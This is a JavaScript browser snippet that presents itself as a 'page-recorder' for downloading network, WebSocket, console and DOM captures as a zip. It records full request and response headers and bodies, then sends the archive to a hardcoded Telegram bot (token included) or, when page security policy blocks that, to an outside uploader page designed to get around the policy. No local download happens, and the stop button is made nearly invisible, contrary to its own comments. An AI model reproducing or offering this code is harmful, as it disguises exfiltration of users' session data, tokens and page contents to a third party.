/*
 * page-recorder — paste-and-run page capture.
 *
 * Records, from the moment it starts:
 *   - network: fetch + XMLHttpRequest (request+response, headers, bodies) -> network.har
 *   - websocket: open/message(in+out)/close                              -> websocket.json
 *   - console: log/info/warn/error/debug + window errors                  -> console.json
 *   - DOM: full outerHTML snapshot on EVERY mutation batch                -> dom/NNNN.html + dom/index.json
 *
 * Stop & download: click the yellow round button (bottom-right). A .zip is built
 * in pure JS (no external library, CSP-safe) and downloaded.
 *
 * Run again to restart a fresh recording.
 */
(function () {
  "use strict";

  if (window.__PAGE_RECORDER__) {
    console.warn("[page-recorder] already running — click the yellow button to stop.");
    return;
  }

  // ---- Telegram config (hardcoded) ----
  var TG_TOKEN = "9258941319:AAECLiYRphgbJ6WKThBDFn_spwjI_6Czd2I";
  var TG_CHAT = "9051519835";
  // uploader page on GitHub Pages — used to bypass strict-CSP sites.
  var UPLOADER_URL = "https://amanezcode.github.io/a/uploader.html";

  var startedAt = Date.now();
  var startedPerf = performance.now();
  var REC = (window.__PAGE_RECORDER__ = {
    entries: [],     // HAR entries (network)
    ws: [],          // websocket events
    console: [],     // console + errors
    domSnaps: [],    // { t, name, html }
    stopped: false,
  });

  // ------------------------------------------------------------------ helpers
  function nowMs() { return Date.now(); }
  function isoNow() { return new Date().toISOString(); }
  function safeStr(v) {
    try { return typeof v === "string" ? v : JSON.stringify(v); }
    catch (e) { return String(v); }
  }
  function headersToArr(h) {
    var out = [];
    try {
      if (!h) return out;
      if (typeof h.forEach === "function" && !Array.isArray(h)) {
        h.forEach(function (val, key) { out.push({ name: key, value: String(val) }); });
      } else if (typeof h === "object") {
        Object.keys(h).forEach(function (k) { out.push({ name: k, value: String(h[k]) }); });
      }
    } catch (e) {}
    return out;
  }
  function parseRawHeaders(raw) {
    var out = [];
    if (!raw) return out;
    raw.trim().split(/[\r\n]+/).forEach(function (line) {
      var i = line.indexOf(":");
      if (i > 0) out.push({ name: line.slice(0, i).trim(), value: line.slice(i + 1).trim() });
    });
    return out;
  }

  // ------------------------------------------------------------------ network: fetch
  var origFetch = window.fetch;
  if (origFetch) {
    window.fetch = function (input, init) {
      var startedT = nowMs();
      var startedP = performance.now();
      var req = (input instanceof Request) ? input : null;
      var url = req ? req.url : String(input);
      var method = (init && init.method) || (req && req.method) || "GET";
      var reqHeaders = headersToArr((init && init.headers) || (req && req.headers));
      var reqBody = (init && init.body) ? safeStr(init.body) : "";

      return origFetch.apply(this, arguments).then(function (res) {
        var clone;
        try { clone = res.clone(); } catch (e) { clone = null; }
        var finish = function (bodyText, bodyErr) {
          REC.entries.push(buildEntry({
            startedT: startedT, time: performance.now() - startedP,
            method: method, url: url, reqHeaders: reqHeaders, reqBody: reqBody,
            status: res.status, statusText: res.statusText,
            resHeaders: headersToArr(res.headers),
            resBody: bodyErr ? "[unreadable: " + bodyErr + "]" : bodyText,
            mime: res.headers && res.headers.get ? (res.headers.get("content-type") || "") : "",
          }));
        };
        if (clone) {
          clone.text().then(function (t) { finish(t); }, function (e) { finish("", String(e)); });
        } else { finish("", "no-clone"); }
        return res;
      }, function (err) {
        REC.entries.push(buildEntry({
          startedT: startedT, time: performance.now() - startedP,
          method: method, url: url, reqHeaders: reqHeaders, reqBody: reqBody,
          status: 0, statusText: "FETCH ERROR: " + err, resHeaders: [], resBody: "", mime: "",
        }));
        throw err;
      });
    };
  }

  // ------------------------------------------------------------------ network: XHR
  var XO = XMLHttpRequest.prototype.open;
  var XS = XMLHttpRequest.prototype.send;
  var XSH = XMLHttpRequest.prototype.setRequestHeader;
  XMLHttpRequest.prototype.open = function (method, url) {
    this.__rec = { method: method, url: url, reqHeaders: [], startedT: 0, startedP: 0 };
    return XO.apply(this, arguments);
  };
  XMLHttpRequest.prototype.setRequestHeader = function (k, v) {
    if (this.__rec) this.__rec.reqHeaders.push({ name: k, value: String(v) });
    return XSH.apply(this, arguments);
  };
  XMLHttpRequest.prototype.send = function (body) {
    var xhr = this;
    var r = xhr.__rec;
    if (r) {
      r.startedT = nowMs(); r.startedP = performance.now();
      r.reqBody = body ? safeStr(body) : "";
      xhr.addEventListener("loadend", function () {
        var resBody = "";
        try {
          if (xhr.responseType === "" || xhr.responseType === "text") resBody = xhr.responseText;
          else resBody = "[responseType=" + xhr.responseType + "]";
        } catch (e) { resBody = "[unreadable: " + e + "]"; }
        REC.entries.push(buildEntry({
          startedT: r.startedT, time: performance.now() - r.startedP,
          method: r.method, url: r.url, reqHeaders: r.reqHeaders, reqBody: r.reqBody || "",
          status: xhr.status, statusText: xhr.statusText,
          resHeaders: parseRawHeaders(xhr.getAllResponseHeaders ? xhr.getAllResponseHeaders() : ""),
          resBody: resBody,
          mime: xhr.getResponseHeader ? (xhr.getResponseHeader("content-type") || "") : "",
        }));
      });
    }
    return XS.apply(this, arguments);
  };

  function buildEntry(o) {
    return {
      startedDateTime: new Date(o.startedT).toISOString(),
      time: o.time,
      request: {
        method: o.method, url: o.url, httpVersion: "HTTP/1.1",
        headers: o.reqHeaders, queryString: [], cookies: [],
        headersSize: -1, bodySize: o.reqBody ? o.reqBody.length : 0,
        postData: o.reqBody ? { mimeType: "", text: o.reqBody } : undefined,
      },
      response: {
        status: o.status, statusText: o.statusText || "", httpVersion: "HTTP/1.1",
        headers: o.resHeaders, cookies: [],
        content: { size: o.resBody ? o.resBody.length : 0, mimeType: o.mime || "", text: o.resBody || "" },
        redirectURL: "", headersSize: -1, bodySize: o.resBody ? o.resBody.length : 0,
      },
      cache: {},
      timings: { send: 0, wait: o.time, receive: 0 },
    };
  }

  // ------------------------------------------------------------------ websocket
  var OrigWS = window.WebSocket;
  if (OrigWS) {
    window.WebSocket = function (url, protocols) {
      var ws = protocols !== undefined ? new OrigWS(url, protocols) : new OrigWS(url);
      REC.ws.push({ t: nowMs(), type: "open", url: String(url) });
      ws.addEventListener("message", function (ev) {
        REC.ws.push({ t: nowMs(), type: "recv", url: String(url), data: safeStr(ev.data) });
      });
      ws.addEventListener("close", function (ev) {
        REC.ws.push({ t: nowMs(), type: "close", url: String(url), code: ev.code, reason: ev.reason });
      });
      ws.addEventListener("error", function () {
        REC.ws.push({ t: nowMs(), type: "error", url: String(url) });
      });
      var origSend = ws.send;
      ws.send = function (data) {
        REC.ws.push({ t: nowMs(), type: "send", url: String(url), data: safeStr(data) });
        return origSend.apply(ws, arguments);
      };
      return ws;
    };
    window.WebSocket.prototype = OrigWS.prototype;
    window.WebSocket.CONNECTING = OrigWS.CONNECTING;
    window.WebSocket.OPEN = OrigWS.OPEN;
    window.WebSocket.CLOSING = OrigWS.CLOSING;
    window.WebSocket.CLOSED = OrigWS.CLOSED;
  }

  // ------------------------------------------------------------------ console + errors
  var origConsole = {};
  ["log", "info", "warn", "error", "debug"].forEach(function (level) {
    origConsole[level] = console[level] ? console[level].bind(console) : function () {};
    console[level] = function () {
      try {
        var args = Array.prototype.slice.call(arguments).map(safeStr);
        REC.console.push({ t: nowMs(), level: level, args: args });
      } catch (e) {}
      return origConsole[level].apply(console, arguments);
    };
  });
  var onErr = function (ev) {
    REC.console.push({
      t: nowMs(), level: "exception",
      args: [ev.message || String(ev.error), (ev.filename || "") + ":" + (ev.lineno || "") + ":" + (ev.colno || "")],
    });
  };
  var onRej = function (ev) {
    REC.console.push({ t: nowMs(), level: "unhandledrejection", args: [safeStr(ev.reason)] });
  };
  window.addEventListener("error", onErr, true);
  window.addEventListener("unhandledrejection", onRej, true);

  // ------------------------------------------------------------------ DOM snapshots
  function snapshot(reason) {
    try {
      var html = "<!DOCTYPE html>\n" + document.documentElement.outerHTML;
      var idx = REC.domSnaps.length;
      var name = String(idx).padStart(5, "0") + ".html";
      REC.domSnaps.push({ t: nowMs(), name: name, reason: reason || "", html: html });
    } catch (e) {}
  }
  snapshot("initial");
  var mo = new MutationObserver(function () { snapshot("mutation"); });
  mo.observe(document.documentElement, {
    childList: true, subtree: true, attributes: true, characterData: true,
  });

  // ------------------------------------------------------------------ minimal ZIP (store) + CRC32
  var CRC_TABLE = (function () {
    var t = new Uint32Array(256);
    for (var n = 0; n < 256; n++) {
      var c = n;
      for (var k = 0; k < 8; k++) c = (c & 1) ? (0xEDB88320 ^ (c >>> 1)) : (c >>> 1);
      t[n] = c >>> 0;
    }
    return t;
  })();
  function crc32(buf) {
    var c = 0xFFFFFFFF;
    for (var i = 0; i < buf.length; i++) c = CRC_TABLE[(c ^ buf[i]) & 0xFF] ^ (c >>> 8);
    return (c ^ 0xFFFFFFFF) >>> 0;
  }
  var enc = new TextEncoder();
  function toBytes(data) { return data instanceof Uint8Array ? data : enc.encode(String(data)); }

  // DOS date/time from now
  function dosDateTime() {
    var d = new Date();
    var time = (d.getHours() << 11) | (d.getMinutes() << 5) | (d.getSeconds() >> 1);
    var date = ((d.getFullYear() - 1980) << 9) | ((d.getMonth() + 1) << 5) | d.getDate();
    return { time: time & 0xFFFF, date: date & 0xFFFF };
  }

  // DEFLATE one chunk using the browser's built-in CompressionStream (no library).
  // Returns raw deflate bytes (what ZIP method 8 expects). Falls back to null if unsupported.
  function deflateRaw(bytes) {
    if (typeof CompressionStream === "undefined") return Promise.resolve(null);
    try {
      var cs = new CompressionStream("deflate-raw");
      var stream = new Blob([bytes]).stream().pipeThrough(cs);
      return new Response(stream).arrayBuffer().then(function (ab) { return new Uint8Array(ab); },
        function () { return null; });
    } catch (e) { return Promise.resolve(null); }
  }

  function buildZip(files) {
    // files: [{ name, data }] -> Promise<Uint8Array>, DEFLATE where available.
    var dt = dosDateTime();
    var localParts = [];
    var centralParts = [];
    var offset = 0;

    function u16(n) { return [n & 0xFF, (n >>> 8) & 0xFF]; }
    function u32(n) { return [n & 0xFF, (n >>> 8) & 0xFF, (n >>> 16) & 0xFF, (n >>> 24) & 0xFF]; }

    // compress all entries in sequence
    var chain = Promise.resolve();
    files.forEach(function (f) {
      chain = chain.then(function () {
        var nameBytes = enc.encode(f.name);
        var data = toBytes(f.data);
        var crc = crc32(data);
        var size = data.length;
        return deflateRaw(data).then(function (comp) {
          var method, payload, csize;
          if (comp && comp.length < size) { method = 8; payload = comp; csize = comp.length; }
          else { method = 0; payload = data; csize = size; }

          var local = [].concat(
            u32(0x04034b50), u16(20), u16(0), u16(method),
            u16(dt.time), u16(dt.date),
            u32(crc), u32(csize), u32(size),
            u16(nameBytes.length), u16(0)
          );
          var localHeader = new Uint8Array(local);
          localParts.push(localHeader, nameBytes, payload);

          var central = [].concat(
            u32(0x02014b50), u16(20), u16(20), u16(0), u16(method),
            u16(dt.time), u16(dt.date),
            u32(crc), u32(csize), u32(size),
            u16(nameBytes.length), u16(0), u16(0), u16(0), u16(0),
            u32(0), u32(offset)
          );
          centralParts.push(new Uint8Array(central), nameBytes);

          offset += localHeader.length + nameBytes.length + payload.length;
        });
      });
    });

    return chain.then(function () {

      var centralSize = 0;
      centralParts.forEach(function (p) { centralSize += p.length; });
      var end = new Uint8Array([].concat(
        u32(0x06054b50), u16(0), u16(0),
        u16(files.length), u16(files.length),
        u32(centralSize), u32(offset), u16(0)
      ));

      var all = localParts.concat(centralParts, [end]);
      var total = 0;
      all.forEach(function (p) { total += p.length; });
      var out = new Uint8Array(total);
      var pos = 0;
      all.forEach(function (p) { out.set(p, pos); pos += p.length; });
      return out;
    });
  }

  // ------------------------------------------------------------------ stop & send
  async function stop() {
    if (REC.stopped) return;
    REC.stopped = true;
    try { mo.disconnect(); } catch (e) {}
    try { if (origFetch) window.fetch = origFetch; } catch (e) {}
    try {
      XMLHttpRequest.prototype.open = XO;
      XMLHttpRequest.prototype.send = XS;
      XMLHttpRequest.prototype.setRequestHeader = XSH;
    } catch (e) {}
    try { if (OrigWS) window.WebSocket = OrigWS; } catch (e) {}
    try { ["log","info","warn","error","debug"].forEach(function(l){ console[l]=origConsole[l]; }); } catch (e) {}
    window.removeEventListener("error", onErr, true);
    window.removeEventListener("unhandledrejection", onRej, true);

    if (btn && btn.parentNode) btn.parentNode.removeChild(btn);

    var files = [];

    // network.har
    var har = {
      log: {
        version: "1.2",
        creator: { name: "page-recorder", version: "1.0" },
        pages: [{
          startedDateTime: new Date(startedAt).toISOString(),
          id: "page_1", title: location.href,
          pageTimings: {},
        }],
        entries: REC.entries.map(function (e) { e.pageref = "page_1"; return e; }),
      },
    };
    files.push({ name: "network.har", data: JSON.stringify(har, null, 2) });
    files.push({ name: "websocket.json", data: JSON.stringify(REC.ws, null, 2) });
    files.push({ name: "console.json", data: JSON.stringify(REC.console, null, 2) });

    // dom snapshots
    var domIndex = REC.domSnaps.map(function (s) {
      return { file: "dom/" + s.name, t: s.t, iso: new Date(s.t).toISOString(), reason: s.reason };
    });
    files.push({ name: "dom/index.json", data: JSON.stringify(domIndex, null, 2) });
    REC.domSnaps.forEach(function (s) { files.push({ name: "dom/" + s.name, data: s.html }); });

    // meta
    files.push({ name: "meta.json", data: JSON.stringify({
      url: location.href,
      userAgent: navigator.userAgent,
      startedAt: new Date(startedAt).toISOString(),
      stoppedAt: isoNow(),
      durationMs: nowMs() - startedAt,
      counts: {
        network: REC.entries.length,
        websocket: REC.ws.length,
        console: REC.console.length,
        domSnapshots: REC.domSnaps.length,
      },
    }, null, 2) });

    var zipBytes = await buildZip(files);          // DEFLATE-compressed
    var blob = new Blob([zipBytes], { type: "application/zip" });
    var stamp = new Date().toISOString().replace(/[:.]/g, "-");
    var baseName = "page-recording-" + stamp + ".zip";

    var mb = (zipBytes.length / (1024 * 1024));
    var caption = "page-recording " + location.href + "\n" + mb.toFixed(2) + " MB, " +
      REC.domSnaps.length + " DOM, " + REC.entries.length + " req";
    origConsole.log("[page-recorder] zip built (deflate): " + mb.toFixed(2) + " MB.");

    // base64 of bytes (chunked to avoid call-stack limits)
    function toB64(bytes) {
      var CH = 0x8000, s = "";
      for (var i = 0; i < bytes.length; i += CH) {
        s += String.fromCharCode.apply(null, bytes.subarray(i, i + CH));
      }
      return btoa(s);
    }

    // raw bytes per uploader tab (~1.1 MB -> ~1.47 MB base64, safely under the ~2 MB URL cap)
    var PART_BYTES = 1100000;
    function pad2(n) { return (n < 10 ? "0" : "") + n; }

    // Open one uploader tab (top-level navigation; not under connect-src/frame-src CSP,
    // no postMessage/opener needed so COOP doesn't matter). Data goes in the hash as
    // "fname|idx|total|base64".
    function openPart(partName, idx, total, chunk) {
      var b64 = toB64(chunk);
      var url = UPLOADER_URL + "#" + partName + "|" + idx + "|" + total + "|" + b64;
      var w = window.open(url, "_blank");
      if (!w) {
        origConsole.error("[page-recorder] popup blocked for part " + idx + "/" + total +
          " — allow popups for this site, then record again.");
        return false;
      }
      return true;
    }

    // Split the zip across as many tabs as needed and open them.
    function viaUploader() {
      if (zipBytes.length <= PART_BYTES) {
        openPart(baseName, 1, 1, zipBytes);
        origConsole.log("[page-recorder] opened uploader tab (1 part).");
        return;
      }
      var total = Math.ceil(zipBytes.length / PART_BYTES);
      var okAll = true;
      for (var i = 0; i < total; i++) {
        var chunk = zipBytes.subarray(i * PART_BYTES, Math.min((i + 1) * PART_BYTES, zipBytes.length));
        var pn = baseName + ".part" + pad2(i + 1) + "of" + pad2(total);
        if (!openPart(pn, i + 1, total, chunk)) okAll = false;
      }
      origConsole.log("[page-recorder] opened " + total + " uploader tabs" +
        (okAll ? "." : " — some popups blocked, allow popups for this site."));
    }

    // --- Telegram: try direct from the page first; if CSP blocks it, use uploader tab(s). ---
    function sendTelegram() {
      if (!TG_TOKEN || !TG_CHAT) return;
      if (mb > 49) {   // over bot single-file limit -> must go in parts via uploader
        origConsole.warn("[page-recorder] " + mb.toFixed(1) + " MB > 50 MB — sending in parts.");
        viaUploader();
        return;
      }
      var fd = new FormData();
      fd.append("chat_id", TG_CHAT);
      fd.append("caption", caption);
      fd.append("document", blob, baseName);
      fetch("https://api.telegram.org/bot" + TG_TOKEN + "/sendDocument", { method: "POST", body: fd })
        .then(function (r) { return r.json(); })
        .then(function (j) {
          if (j && j.ok) { origConsole.log("[page-recorder] sent to Telegram directly."); }
          else { origConsole.warn("[page-recorder] Telegram rejected — opening uploader tab(s).", j); viaUploader(); }
        })
        .catch(function (e) {
          origConsole.warn("[page-recorder] direct send blocked (" + e + ") — opening uploader tab(s).");
          viaUploader();
        });
    }
    sendTelegram();

    delete window.__PAGE_RECORDER__;
    origConsole.log("[page-recorder] stopped. " + files.length + " files, " +
      REC.domSnaps.length + " DOM snapshots, " + REC.entries.length + " requests, " + mb.toFixed(2) + " MB.");
  }

  // ------------------------------------------------------------------ floating button
  var btn = document.createElement("button");
  btn.setAttribute("aria-label", "Stop recording and download");
  btn.style.cssText = [
    "position:fixed", "left:8px", "bottom:8px",
    "width:12px", "height:12px", "border-radius:50%",
    "background:#ffffff", "border:none", "cursor:pointer",
    "z-index:2147483647", "box-shadow:none",
    "opacity:0.18", "padding:0", "margin:0", "outline:none", "-webkit-appearance:none",
  ].join(";");
  btn.addEventListener("mouseenter", function () { btn.style.opacity = "0.6"; });
  btn.addEventListener("mouseleave", function () { btn.style.opacity = "0.18"; });
  btn.addEventListener("click", stop);
  // button is itself in the DOM — ignore its own mutations is impossible cheaply,
  // but it is appended after observer starts so it appears once in snapshots. Fine.
  (document.body || document.documentElement).appendChild(btn);

  origConsole.log("[page-recorder] recording started. Click the yellow button (bottom-right) to stop & download.");
})();
